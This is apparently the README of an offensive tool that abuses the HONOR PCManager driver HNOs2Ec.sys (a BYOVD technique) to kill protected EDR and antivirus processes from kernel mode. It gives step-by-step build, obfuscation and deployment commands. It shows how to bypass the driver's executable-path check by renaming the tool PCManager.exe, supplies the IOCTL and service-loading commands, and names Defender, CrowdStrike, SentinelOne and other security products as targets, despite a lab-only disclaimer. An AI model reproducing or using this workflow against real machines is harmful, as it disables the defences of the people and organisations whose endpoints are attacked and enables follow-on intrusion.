# HNOs2Ec-Killer-C

A user-mode BYOVD (Bring Your Own Vulnerable Driver) project that uses the
HONOR PCManager driver `HNOs2Ec.sys` to terminate processes from kernel mode,
including protected processes (PPL) such as EDR/AV services.

> ⚠️ **For authorized lab and educational use only.** Run only in an isolated
> VM with snapshots. This tool loads a kernel driver and repeatedly terminates
> configured processes.

## Driver information

| Item | Value |
|---|---|
| Driver | `HNOs2Ec.sys` (HONOR PCManager) |
| SHA-256 | `EBCB856723BD023C7ECB40FC71B3FF2ED3795FA08313F397569866167655DADF` |
| Device | `\\.\HNOs2EcX64` |
| IOCTL | `0x22400C` |
| Input | 4-byte PID (`DWORD`) |
| Effect | Driver terminates the target process in kernel context via `ZwTerminateProcess` |
| LOLDrivers status | Verify current status. Earlier note: not listed as of 2026-08-15; added to LOLDrivers around 2026-11-29. Check the exact sample and Microsoft blocklist/HVCI status before use. |

The driver is **not included** in this repository. Download the matching
`HNOs2Ec.sys` sample from [LOLDrivers](https://www.loldrivers.io/) and verify
its SHA-256 before use:

```powershell
Get-FileHash .\HNOs2Ec.sys -Algorithm SHA256
```

## Quick start (lab VM)

1. **Build** `HNOs2Ec-Killer-C.sln` in Visual Studio 2026 (see
   [Build configurations](#build-configurations)). Use `Release | x64` if you
   do not need OLLVM, or `Release-OLLVM | x64` for the obfuscated build.
2. **Download** `HNOs2Ec.sys` from LOLDrivers and verify the SHA-256 above.
3. **Copy the tool and driver into the allowed folder**, renaming the EXE to
   `PCManager.exe` (required — see [Why the EXE must be in this folder](#why-the-exe-must-be-in-this-folder-auth-bypass)):

   ```cmd
   mkdir "C:\Program Files\HONOR\PCManager"
   copy "x64\Release\HNOs2Ec-Killer-C.exe" "C:\Program Files\HONOR\PCManager\PCManager.exe"
   copy "HNOs2Ec.sys" "C:\Program Files\HONOR\PCManager\"
   ```

   For the obfuscated build, copy from `x64\Release-OLLVM\HNOs2Ec-Killer-C.exe`
   instead.

4. **Open Command Prompt as Administrator** and run:

   ```cmd
   cd /d "C:\Program Files\HONOR\PCManager"
   PCManager.exe
   ```

5. The tool loads the driver, kills matching target processes every 500 ms, and
   kills them again if they restart. Press **Ctrl+C** to stop and unload the
   driver service.

## Why the EXE must be in this folder (auth bypass)

`HNOs2Ec.sys` does not allow every process to open its device. Its
`IRP_MJ_CREATE` handler checks the caller's **full executable path** against
12 hardcoded HONOR paths (6 executable names in 2 base directories):

| Base directory | Accepted executable names |
|---|---|
| `C:\Program Files\HONOR\PCManager\` | `PCManagerMainService.exe`, `MBAMessageCenter.exe`, `MBAMonitorService.exe`, `PCManager.exe`, `MBALogSampleService.exe`, `HnPerformanceCenter.exe` |
| `C:\Program Files\HONOR\BasicService\` | Same 6 names |

If you run the EXE from another location (Desktop, `C:\Users\Public`, build
output folder, etc.), the driver rejects `CreateFile("\\\\.\\HNOs2EcX64")` with
**error 537**. That is why this guide copies and renames the EXE to
`C:\Program Files\HONOR\PCManager\PCManager.exe`.

> **Important:** The EXE name and folder both matter. Renaming only the file
> without placing it under one of the two base directories — or placing it in
> the right folder but keeping the name `HNOs2Ec-Killer-C.exe` — will still fail
> with error 537.

## Build configurations

Open `HNOs2Ec-Killer-C.sln` in **Visual Studio 2026**:

| Configuration | Toolset | Obfuscation | Output |
|---|---|---|---|
| `Release \| x64` | MSVC `v145` | None (no OLLVM needed) | `x64\Release\HNOs2Ec-Killer-C.exe` |
| `Release-OLLVM \| x64` | `ClangCL` + OLLVM 16 | `-sub`, `-split`, `-fla`, `-bcf` | `x64\Release-OLLVM\HNOs2Ec-Killer-C.exe` |
| `Debug \| x64` | MSVC `v145` | None (for debugging) | `x64\Debug\HNOs2Ec-Killer-C.exe` |

### Notes

- `Release | x64` is the normal build and works on any machine with Visual
  Studio 2026 + Desktop development with C++ (no ClangCL/OLLVM required).
- `Release-OLLVM | x64` needs ClangCL and OLLVM 16. Its settings are in
  `Directory.build.props`:
  ```xml
  <LLVMInstallDir>C:\Program Files\Microsoft Visual Studio\18\Community\VC\Tools\Llvm\x64</LLVMInstallDir>
  <LLVMToolsVersion>16</LLVMToolsVersion>
  ```
  The folder `...\VC\Tools\Llvm\x64\lib\clang\16\include` must exist.
- If you use Visual Studio 2022 instead of 2026, change the MSVC platform
  toolset from `v145` to `v143` in the project properties.

## Usage options

```cmd
"C:\Program Files\HONOR\PCManager\PCManager.exe"
```
Normal mode: creates/starts the `HNOs2EcKiller` driver service, opens
`\\.\HNOs2EcX64`, scans and kills matching processes every 500 ms, and stops
and deletes the service on `Ctrl+C`.

```cmd
"C:\Program Files\HONOR\PCManager\PCManager.exe" --once
```
Scans and kills matching processes once, then exits.

```cmd
"C:\Program Files\HONOR\PCManager\PCManager.exe" --attach
```
Driver already loaded: skip service create/start/stop and just open
`\\.\HNOs2EcX64`. It still runs the 500 ms kill loop; combine with `--once`
for a single pass:

```cmd
"C:\Program Files\HONOR\PCManager\PCManager.exe" --attach --once
```

```cmd
"C:\Program Files\HONOR\PCManager\PCManager.exe" ExtraEdr.exe AnotherAV.exe
```
Add extra process names to the target list for this run.

```cmd
"C:\Program Files\HONOR\PCManager\PCManager.exe" --help
```
Show all options.

## Manual driver service (optional)

If you prefer to load the driver yourself before running the tool:

```cmd
sc create HNOs2EcKiller type= kernel binPath= "C:\Program Files\HONOR\PCManager\HNOs2Ec.sys"
sc start HNOs2EcKiller
"C:\Program Files\HONOR\PCManager\PCManager.exe" --attach
```

Stop and delete the service when finished:

```cmd
sc stop HNOs2EcKiller
sc delete HNOs2EcKiller
```

Only one copy of `HNOs2Ec.sys` can be loaded at a time because the driver uses
a fixed device name. If another service already loaded it, starting a second
one fails with **error 183**. Stop the old service first (or reboot the VM).

## Changing the target process list

There are three ways to choose which processes are terminated:

1. **Edit `main.c`** — add or remove names in `kDefaultTargets[]`. Common
   Defender/MDE/Sense, CrowdStrike, SentinelOne, Sophos, ESET, etc. names are
   already listed.
2. **Create `targets.txt`** next to `PCManager.exe` with one process name per
   line:
   ```text
   MsMpEng.exe
   MsSense.exe
   MyCustomEDR.exe
   ```
3. **Pass names on the command line** as shown in the usage section.

Matching is case-insensitive. The scan repeats every 500 ms, so target
processes that are automatically restarted are terminated again.

## How it works

1. **Bypass the path check** — the tool runs as `PCManager.exe` inside
   `C:\Program Files\HONOR\PCManager\`, so the driver accepts its
   `CreateFile` request.
2. **Load the driver** — `HNOs2Ec.sys` is registered as a kernel service and
   started.
3. **Open the device** — the tool opens `\\.\HNOs2EcX64`.
4. **Find and terminate targets** — it lists processes with
   `CreateToolhelp32Snapshot`, matches their names against the target list, and
   sends IOCTL `0x22400C` with each PID. The driver calls `ZwTerminateProcess`
   from kernel mode, so PPL-protected processes can also be terminated.
5. **Repeat** — the scan runs again every 500 ms, killing restarted processes
   until you press `Ctrl+C`.

## Troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| `Failed to open \\.\HNOs2EcX64: error 537` | Caller path/name not in driver allow list | Copy EXE to `C:\Program Files\HONOR\PCManager\PCManager.exe` and driver to the same folder |
| `StartService failed: 183` | Another copy of the driver already loaded (fixed device name) | Stop the other service or reboot the VM; load only one copy |
| `Failed to open ... error 2` | Driver not loaded (e.g. used `--attach`) | Start the service or run without `--attach` |
| `error 5` / access denied | Not running as Administrator | Run `cmd` as Administrator |
| Service start fails / driver blocked | HVCI, signature, or Microsoft vulnerable driver blocklist | Check LOLDrivers HVCI results and blocklist on the VM |
| `Release-OLLVM` build fails: LLVM toolset not found | ClangCL/OLLVM 16 missing or wrong path | Use `Release \| x64` or fix `Directory.build.props` / install `lib\clang\16` |

## Notes and limitations

- Requires Administrator privileges to create/start the kernel service.
- Must run from `C:\Program Files\HONOR\PCManager\` (or `BasicService\`) with an
  accepted executable name; otherwise `CreateFile` fails with error 537.
- Loading depends on Windows version, HVCI/VBS, and Microsoft's vulnerable
  driver blocklist. Check current LOLDrivers status and per-sample HVCI results.
- Driver loading, service creation, device access, and IOCTLs are observable by
  Defender/MDE/Sense. OLLVM obfuscation only helps with static reverse
  engineering; it does not hide runtime behavior.
- Driver is not included; verify the SHA-256 above after downloading from
  LOLDrivers.
- Test only in an authorized isolated lab VM.

## Credits

- HONOR PCManager `HNOs2Ec.sys` driver research and original PoC:
  BlackSnufkin/BYOVD and contributors
- [LOLDrivers](https://www.loldrivers.io/) — vulnerable driver catalog
- [Microsoft vulnerable driver blocklist](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/windows-defender-application-control/design/microsoft-recommended-driver-block-rules)

## License

Source code in this project is licensed under the MIT License. The driver
`HNOs2Ec.sys` remains the property of HONOR and is not redistributed here.
